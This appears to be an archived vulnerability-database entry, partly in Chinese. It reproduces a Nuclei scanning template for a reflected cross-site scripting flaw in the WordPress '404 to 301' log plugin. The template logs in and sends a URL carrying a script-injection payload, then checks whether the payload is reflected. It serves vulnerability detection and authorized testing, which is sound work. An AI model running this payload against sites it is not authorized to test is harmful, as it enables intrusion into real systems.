---
title: '404-to-301-xss: WordPress 404 to 301 Log Manager <3.1.2 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/404-to-301-xss.yaml
biupoc_url: https://poc.biu.life/ti/-KU_X72fFZreOxwyRjp2eGFStXr7jgfJWUV3ZZMSSD8M1mX-V-vr0Fi01kCZYpYsB_nejhDVVl8jF1RJVJ0H0PrbKfOc1XsA1owwZ5u3K01XjpzVWU0DB7I4bRoOPie-C48UVQ
references:
- https://www.pluginvulnerabilities.com/2022/06/07/vulnerability-details-reflected-cross-site-scripting-xss-in-404-to-301/
- https://wpscan.com/vulnerability/5bc359b4-9acb-474b-9865-c03b14c49d2c/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-404-to-301-redirect-log-and-notify-404-errors-cross-site-scripting-2-3-1/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-404-to-301-redirect-log-and-notify-404-errors-cross-site-scripting-2-3-0
- https://www.exploit-db.com/exploits/40732
- https://www.securify.nl/blog/pwning-wordpress-with-cross-site-scripting/
- https://wordpress.org/plugins/404-to-301/
- https://github.com/advisories/GHSA-ph5r-wpp4-cgh6
---

# 404-to-301-xss: WordPress 404 to 301 Log Manager <3.1.2 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-KU_X72fFZreOxwyRjp2eGFStXr7jgfJWUV3ZZMSSD8M1mX-V-vr0Fi01kCZYpYsB_nejhDVVl8jF1RJVJ0H0PrbKfOc1XsA1owwZ5u3K01XjpzVWU0DB7I4bRoOPie-C48UVQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress 404 to 301 Log Manager 3.1.2 does not escape some URLs before outputting them back in attributes, leading to reflected cross-site scripting.

## PoC

```yaml
id: 404-to-301-xss

info:
  name: WordPress 404 to 301 Log Manager <3.1.2 - Cross-Site Scripting
  author: Akincibor
  severity: medium
  description: WordPress 404 to 301 Log Manager 3.1.2 does not escape some URLs before outputting them back in attributes, leading to reflected cross-site scripting.
  reference:
    - https://wpscan.com/vulnerability/4a310b4f-79fa-4b74-93f8-e4522921abe1
    - https://wordpress.org/plugins/404-to-301
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: wpscan,wp-plugin,xss,wp,wordpress,authenticated,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/admin.php?page=jj4t3-logs&a"><script>alert(1)</script> HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"><script>alert(1)</script>'
          - '404 Error Logs'
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ea19f8352dbac996d1290a2fd775ce32eb194ecf7f82d824394632d1e2313eb602207160a87fa5544127cf6436af44287ad9acff886de669a7790806c84ce4d1502d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_404-to-301-xss-wordpress-404-to-301-log-manager-3-1-2-cross-site-scripting.yaml`](../../pocs/2025/2025_404-to-301-xss-wordpress-404-to-301-log-manager-3-1-2-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/404-to-301-xss.yaml
- https://www.pluginvulnerabilities.com/2022/06/07/vulnerability-details-reflected-cross-site-scripting-xss-in-404-to-301/
- https://wpscan.com/vulnerability/5bc359b4-9acb-474b-9865-c03b14c49d2c/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-404-to-301-redirect-log-and-notify-404-errors-cross-site-scripting-2-3-1/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-404-to-301-redirect-log-and-notify-404-errors-cross-site-scripting-2-3-0
- https://www.exploit-db.com/exploits/40732
- https://www.securify.nl/blog/pwning-wordpress-with-cross-site-scripting/
- https://wordpress.org/plugins/404-to-301/
- https://github.com/advisories/GHSA-ph5r-wpp4-cgh6
